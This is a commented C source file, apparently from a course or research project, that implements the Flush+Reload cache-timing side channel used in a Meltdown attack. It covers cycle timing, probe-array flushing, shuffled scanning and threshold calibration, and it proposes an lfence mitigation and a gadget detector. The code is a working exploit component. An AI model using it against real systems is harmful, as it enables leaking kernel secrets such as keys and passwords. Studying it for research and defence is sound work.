/*
 * flush_reload.c - Flush+Reload Side Channel Implementation
 *
 * CK (march 10): before we talk about meltdown at all, you need to understand
 * what this file does. because without this, the attack is blind.
 *
 * here is the core problem we are solving:
 * the CPU reads kernel memory speculatively... but then rolls back.
 * registers are restored. memory writes are undone. architecturally,
 * nothing happened. so how do we know what the CPU read?
 *
 * answer: the CPU left a fingerprint in the CACHE.
 * cache state is microarchitectural, not architectural. the rollback
 * does not touch it. one specific cache line stayed hot after the rollback.
 * which cache line? the one corresponding to the secret byte value.
 * THIS FILE reads that fingerprint.
 *
 * the technique is called flush+reload. it works in three steps:
 *   FLUSH  - evict all probe pages from cache so we start clean
 *   [gadget runs and encodes secret byte into cache - see tsx.h]
 *   RELOAD - time every probe page. the hot one reveals the secret byte.
 *
 * this file implements flush and reload. tsx.h implements the gadget.
 * together they are the complete attack.
 */

#include "flush_reload.h"

#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>

// time_access - measure how long one memory access takes, in CPU cycles
//
// CK (march 11): this is the lowest level primitive. everything in this
// file ultimately depends on being able to accurately time a single load.
//
// to understand why we need this: modern CPUs have a memory hierarchy.
// L1 cache hit:  ~4 cycles
// L2 cache hit:  ~12 cycles
// L3 cache hit:  ~40 cycles
// DRAM access:   ~200-300 cycles
//
// these numbers are different enough that we can TELL THEM APART by timing.
// if a memory access takes 40 cycles, it was in L3. if it takes 250, it
// came from DRAM. that distinction is everything. the entire side channel
// depends on this timing difference being measurable and reliable.
//
// how we measure:
//
//   mem_fence()   - full memory barrier (mfence instruction). the CPU executes
//                   instructions out of order for performance. without this
//                   fence, the CPU might start the load BEFORE the first rdtsc
//                   or complete rdtsc BEFORE the load finishes. either way we
//                   measure the wrong thing. mfence says: FINISH EVERYTHING
//                   BEFORE THIS POINT before doing anything after it.
//
//   start = rdtsc - rdtsc = read time stamp counter. this is a 64-bit hardware
//                   register that increments every single CPU clock cycle since
//                   boot. reading it gives us a timestamp in cycles. on a
//                   3.7 GHz machine it ticks 3.7 billion times per second.
//                   subtracting two readings = elapsed cycles = elapsed time.
//
//   dummy = *addr - the load we are timing. we access the byte at addr.
//                   "volatile" is NOT optional here. without volatile, the
//                   compiler sees that dummy is never used downstream and
//                   DELETES THE ENTIRE LOAD as a dead code optimization.
//                   we would be timing an empty loop. volatile tells the
//                   compiler: this load has side effects you cannot see,
//                   DO NOT remove it.
//
//   mem_fence()   - second barrier. forces the load to fully complete and
//                   retire before we read the end timestamp. without this,
//                   rdtsc can execute out of order BEFORE the load finishes
//                   and we measure 0 cycles for a DRAM access. nonsense.
//
//   end = rdtsc   - stop timestamp. end - start = elapsed cycles for the load.
//
//   (void)dummy   - tells the compiler "yes i know dummy is unused, shut up".
//                   suppresses the unused variable warning. we loaded the
//                   value to create the timing event, not to use the value.
//
// WHY TWO FENCES AND NOT ONE?
// rdtsc itself is not a serializing instruction. the CPU can speculatively
// execute loads BEFORE the first rdtsc fires and AFTER the second rdtsc fires.
// we need a fence on BOTH SIDES to guarantee the load is strictly BETWEEN
// the two rdtsc calls. one fence is not enough.
uint64_t time_access(volatile uint8_t *addr)
{
    uint64_t start, end;
    volatile uint8_t dummy;

    mem_fence();
    start = read_tsc();
    dummy = *addr;
    mem_fence();
    end   = read_tsc();

    (void)dummy;
    return end - start;
}

// flush_probe_array - evict all 256 probe pages from every cache level
//
// CK (march 12): the probe array is 256 pages, one page per possible byte
// value (0-255). the gadget in tsx.h will touch exactly one of these pages
// based on the secret byte it reads. to know WHICH page the gadget touched,
// we need all pages to be cold (not in cache) BEFORE the gadget runs.
// if any page is already hot, we cannot tell if the gadget touched it or
// if it was just leftover from a previous iteration. false positive.
//
// so we call this at the start of every single byte attempt. clean slate.
//
// clflush: this is an x86 instruction that evicts one 64-byte cache line
// from ALL cache levels (L1, L2, L3) simultaneously. we call it on the
// first byte of each page. one clflush per page is enough because we only
// ever access the first byte of each page in the gadget and the scan.
//
// why is flushing just one byte per page sufficient?
// clflush works on CACHE LINES, not bytes. a cache line is 64 bytes.
// when you clflush any address, the entire 64-byte aligned block containing
// it gets evicted. since we only ever access probe_array[i * 4096 + 0],
// that one clflush evicts the only cache line we care about for page i.
//
// the mem_fence() at the end is NOT optional.
// clflush is not a serializing instruction. the CPU can issue all 256
// clflushes and continue executing instructions while they complete in the
// background. without the fence, we might start the gadget before some
// flushes finish, leaving stale hot pages that give wrong results.
// mem_fence() = WAIT until all 256 flushes are actually done.
void flush_probe_array(volatile uint8_t *probe_array)
{
    int i;
    for (i = 0; i < PROBE_ENTRIES; i++) {
        cache_flush(&probe_array[i * PROBE_PAGE_SIZE]);
    }
    mem_fence();
}

// scan_probe_array_thresh - find which probe page the gadget touched
//
// CK (march 12): this is the RELOAD step. the gadget has run. one probe
// page is now hot in L3 cache. its index (0-255) is the secret byte value.
// we find it by timing all 256 pages and looking for the fast one.
//
// before we scan, we shuffle the scan order. here is why that matters:
//
// the CPU has a HARDWARE PREFETCHER. it watches your memory access patterns
// and tries to predict what you will access next. if it sees you accessing
// addresses 0, 4096, 8192, 12288... it recognizes the stride and starts
// loading future addresses into cache BEFORE you ask for them.
//
// if we scan pages 0, 1, 2, 3 ... 255 in order, the prefetcher loads
// page[1] while we are measuring page[0], loads page[2] while we measure
// page[1], and so on. by the time we get to page[42], it is ALREADY IN
// CACHE even though the gadget never touched it. we would report 42 as
// the secret byte even if the real secret was something else. WRONG.
//
// fix: FISHER-YATES SHUFFLE. randomize the scan order before scanning.
// the prefetcher cannot predict a random sequence. it gives up.
// no spurious cache hits. results are clean.
//
// fisher-yates algorithm:
//   start with order[] = [0, 1, 2, ... 255]
//   for i from 255 down to 1:
//     pick j = random integer in [0, i]  (inclusive)
//     swap order[i] and order[j]
//   result: uniformly random permutation. every ordering equally likely.
//
// after shuffling, we scan in the random order. for each page:
//   time_access() < threshold -> cache hit -> gadget touched this page
//                                             -> return its index = secret byte
//   time_access() >= threshold -> cache miss -> not the secret page, continue
//
// if we scan all 256 and find nothing below threshold, return -1.
// this means the speculation window did not open wide enough this round.
// the caller retries up to MAX_RETRIES (1000) times per byte.
int scan_probe_array_thresh(volatile uint8_t *probe_array, int threshold)
{
    int order[PROBE_ENTRIES];
    int i;

    // build random scan order using fisher-yates shuffle
    // this defeats the hardware prefetcher completely
    for (i = 0; i < PROBE_ENTRIES; i++) {
        order[i] = i;
    }
    for (i = PROBE_ENTRIES - 1; i > 0; i--) {
        int j    = rand() % (i + 1);
        int tmp  = order[i];
        order[i] = order[j];
        order[j] = tmp;
    }

    // scan in random order, return index of first cache hit
    for (i = 0; i < PROBE_ENTRIES; i++) {
        int idx = order[i];
        volatile uint8_t *target = &probe_array[idx * PROBE_PAGE_SIZE];
        if (time_access(target) < (uint64_t)threshold) {
            return idx;   // cache hit -> this index is the secret byte
        }
    }

    return -1;   // no hit found this round, caller will retry
}

// -------------------------------------------------------------------------
// threshold calibration
// -------------------------------------------------------------------------

// cmp_u64 - comparator for qsort on uint64_t arrays
//
// CK (march 13): qsort() is the standard C library sort function. it needs
// a comparator function that takes two void* pointers (generic pointers to
// elements) and returns negative if a < b, zero if a == b, positive if a > b.
//
// we cast the void* to uint64_t* and dereference to get the actual values.
//
// IMPORTANT: you cannot just return (va - vb) even though it looks right.
// uint64_t is unsigned. if va=0 and vb=1:
//   va - vb = 0 - 1 = 0xFFFFFFFFFFFFFFFF (wraps around to a huge number)
// qsort would think va > vb and sort descending instead of ascending.
// explicit if/else comparison avoids this unsigned underflow trap entirely.
static int cmp_u64(const void *a, const void *b)
{
    uint64_t va = *(const uint64_t *)a;
    uint64_t vb = *(const uint64_t *)b;
    if (va < vb) return -1;
    if (va > vb) return  1;
    return 0;
}

// median_u64 - compute median of a uint64_t array
//
// CK (march 13): sorts the array then returns the middle value.
// for even n: average of the two middle values.
// for odd n: exact middle value.
//
// this SORTS THE ARRAY IN PLACE. the caller's array is modified.
// that is fine here because we call this right before freeing the arrays.
//
// why median and not mean? because timing measurements have LONG TAILS.
// occasionally an OS interrupt, context switch, or cache eviction by another
// process fires during a measurement and adds thousands of extra cycles to
// that one sample. one bad sample pulls the mean far away from the true value.
//
// example of why mean fails:
//   199 measurements of 40 cycles, 1 bad measurement of 5000 cycles
//   mean = (199 * 40 + 5000) / 200 = 64.8 cycles... WRONG, true value is 40
//   median = sort then pick middle = 40 cycles... CORRECT
//
// the median is the middle value after sorting. outliers go to the ends
// of the sorted array and do not affect the middle. robust against noise.
static uint64_t median_u64(uint64_t *arr, int n)
{
    qsort(arr, (size_t)n, sizeof(uint64_t), cmp_u64);
    if (n % 2 == 0) {
        return (arr[n/2 - 1] + arr[n/2]) / 2;
    }
    return arr[n/2];
}

// calibrate_threshold - find the right hit/miss boundary for THIS machine
//
// CK (march 13): the core problem this solves:
// to use flush+reload we need a threshold T such that:
//   access time < T -> cache hit (gadget touched this page)
//   access time >= T -> cache miss (gadget did not touch this page)
//
// on bare metal intel, L3 hit is ~40 cycles and DRAM is ~250 cycles.
// a threshold of 150 sits comfortably between them and works fine.
//
// but on a VM, the hypervisor intercepts rdtsc and adds overhead.
// virtualbox typically adds 50-200 extra cycles to EVERY rdtsc call.
// suddenly a cache hit that really took 40 cycles is measured as 140-240
// cycles. and DRAM that took 250 cycles is measured as 350-450 cycles.
// a fixed threshold of 150 would classify real cache hits as misses.
// the attack would see nothing and produce garbage.
//
// solution: measure the actual hit and miss latencies on THIS specific
// machine right now, then compute a threshold between them dynamically.
//
// the full algorithm step by step:
//
// STEP 1: allocate a fresh page with mmap
//   MAP_PRIVATE | MAP_ANONYMOUS means: private to this process, no file
//   backing, just raw memory. the kernel uses lazy allocation... it does
//   not assign a physical page yet. the virtual address exists but there
//   is no physical RAM behind it yet.
//
// STEP 2: touch the page (*page = 1) to trigger a page fault
//   the first access to a lazily allocated page causes a PAGE FAULT.
//   the kernel handles it by assigning a real physical page and mapping it.
//   we do this BEFORE the measurement loop. why? because a page fault takes
//   MICROSECONDS (kernel involvement), not cycles. if the first miss
//   measurement triggered a page fault instead of a DRAM access, miss_times[0]
//   would be thousands of times larger than a real DRAM access. it would
//   corrupt the median. doing it here pays the fault cost outside the loop.
//
// STEP 3: collect 200 MISS measurements
//   cache_flush(page) - evict from L1/L2/L3. next access MUST go to DRAM.
//   mem_fence()       - ensure eviction is complete before timing
//   miss_times[i] = time_access(page) - fetches from DRAM, slow
//   after time_access returns, page is back in L1 (we just loaded it).
//   this sets up step 4...
//
// STEP 4: collect 200 HIT measurements immediately after step 3
//   page is still hot in L1 from the miss measurement just above.
//   we do NOT flush between miss and hit. that would defeat the purpose.
//   mem_fence() - just ensures the miss measurement fully retired first
//   hit_times[i] = time_access(page) - hits L1, fast
//
// STEP 5: compute medians of both arrays
//   median_miss = middle value of miss_times after sorting
//   median_hit  = middle value of hit_times after sorting
//   using median because of the long tail problem explained above in median_u64
//
// STEP 6: compute threshold = median_hit + 60% * (median_miss - median_hit)
//   this puts the boundary 60% of the way from hit toward miss.
//
//   example: median_hit=40, median_miss=250
//     gap = 250 - 40 = 210
//     60% of gap = 126
//     threshold = 40 + 126 = 166
//
//   anything below 166 = cache hit. anything above 166 = DRAM access.
//
//   WHY 60% AND NOT 50%?
//   two ways to be wrong:
//     threshold too LOW: we miss some real cache hits -> byte not recovered
//                        this round -> caller retries -> just SLOWER
//     threshold too HIGH: we count noise as cache hits -> WRONG BYTE
//                         recovered -> corrupts the result
//   being slower is recoverable. being wrong is not.
//   bias toward miss side = conservative = correct results, sometimes slower.
int calibrate_threshold(void)
{
    const int N = 200;   // 200 samples gives stable median, runs in milliseconds

    uint64_t *miss_times;
    uint64_t *hit_times;
    uint64_t  median_miss, median_hit;
    int       result;
    int       i;

    // allocate one fresh page for calibration
    volatile uint8_t *page = (volatile uint8_t *)mmap(
        NULL, PROBE_PAGE_SIZE,
        PROT_READ | PROT_WRITE,
        MAP_PRIVATE | MAP_ANONYMOUS,
        -1, 0
    );
    if (page == MAP_FAILED) {
        // mmap failed (out of memory?) - fall back to hardcoded default
        return CACHE_HIT_THRESHOLD_DEFAULT;
    }

    // trigger page fault now, outside the measurement loop
    // this ensures miss_times[0] measures a real DRAM access, not a page fault
    *page = 1;

    miss_times = (uint64_t *)malloc((size_t)N * sizeof(uint64_t));
    hit_times  = (uint64_t *)malloc((size_t)N * sizeof(uint64_t));

    if (!miss_times || !hit_times) {
        // malloc failed - clean up everything and use hardcoded fallback
        // free(NULL) is safe in C so no crash even if first malloc failed
        free(miss_times);
        free(hit_times);
        munmap((void *)page, PROBE_PAGE_SIZE);
        return CACHE_HIT_THRESHOLD_DEFAULT;
    }

    for (i = 0; i < N; i++) {
        // MISS measurement: flush the page then time the reload from DRAM
        cache_flush(page);
        mem_fence();
        miss_times[i] = time_access(page);

        // HIT measurement: page is still hot in L1 from the line above
        // deliberately NO flush here... we want to measure a cache hit
        mem_fence();
        hit_times[i] = time_access(page);
    }

    median_miss = median_u64(miss_times, N);
    median_hit  = median_u64(hit_times,  N);

    free(miss_times);
    free(hit_times);
    munmap((void *)page, PROBE_PAGE_SIZE);

    // 60/40 split biased toward miss side
    // missing a hit = retry = slower but correct
    // counting noise as hit = wrong byte = unacceptable
    result = (int)(median_hit + (median_miss - median_hit) * 60 / 100);

    return result;
}

// ==========================================================================
// CK (march 16): PROPOSED IMPROVEMENT - compile time gadget detection
// ==========================================================================
//
// the attack encoded the secret byte into cache using this pattern:
//   load from kernel address -> use result to index probe array
//
// this specific pattern (load -> dependent memory access) is detectable
// at compile time by analyzing the source code or compiler IR.
//
// if we insert an lfence instruction between the load and the index:
//   lfence = load fence. NOTHING AFTER LFENCE EXECUTES UNTIL ALL LOADS
//   BEFORE IT HAVE FULLY RETIRED. "retired" means the fault has been
//   processed and the instruction is no longer speculative.
//   so the probe array access can NEVER happen speculatively.
//   no speculative access = no cache encoding = scan finds nothing = attack fails.
//
// we demonstrated this experimentally:
//   without lfence: 128/128 bytes read, 0% error rate, 1.1 KB/s
//   with one lfence: 9/128 bytes read, 92.97% error rate, 0.0 KB/s
//   one instruction. complete collapse of the attack.
//
// proposed endterm contribution:
//   build a static analysis tool (python scanner or llvm IR pass) that
//   detects load -> dependent-access chains in C source code, flags them
//   as potential meltdown gadgets, and optionally emits a patched version
//   with lfence inserted after the flagged load.
//   zero runtime overhead on code paths that do not contain gadgets.
//   works where KPTI is unavailable: embedded systems, RTOS, old hardware,
//   custom kernel modules.
//
// what the hardened scan function would look like (NOT compiled, proposed only):
//
// #ifdef PROPOSED_LFENCE_MITIGATION
// int scan_probe_array_hardened(volatile uint8_t *probe_array, int threshold)
// {
//     int order[PROBE_ENTRIES];
//     int i;
//
//     for (i = 0; i < PROBE_ENTRIES; i++) order[i] = i;
//     for (i = PROBE_ENTRIES - 1; i > 0; i--) {
//         int j = rand() % (i + 1);
//         int tmp = order[i]; order[i] = order[j]; order[j] = tmp;
//     }
//
//     for (i = 0; i < PROBE_ENTRIES; i++) {
//         int idx = order[i];
//         volatile uint8_t *target = &probe_array[idx * PROBE_PAGE_SIZE];
//
//         asm volatile("lfence" ::: "memory");
//         // inserted by static analyzer. forces retirement of any pending
//         // speculative loads before time_access runs.
//         // SPECULATION WINDOW CLOSED. no encoding. scan finds nothing.
//
//         if (time_access(target) < (uint64_t)threshold) {
//             return idx;
//         }
//     }
//     return -1;
// }
// #endif
// ==========================================================================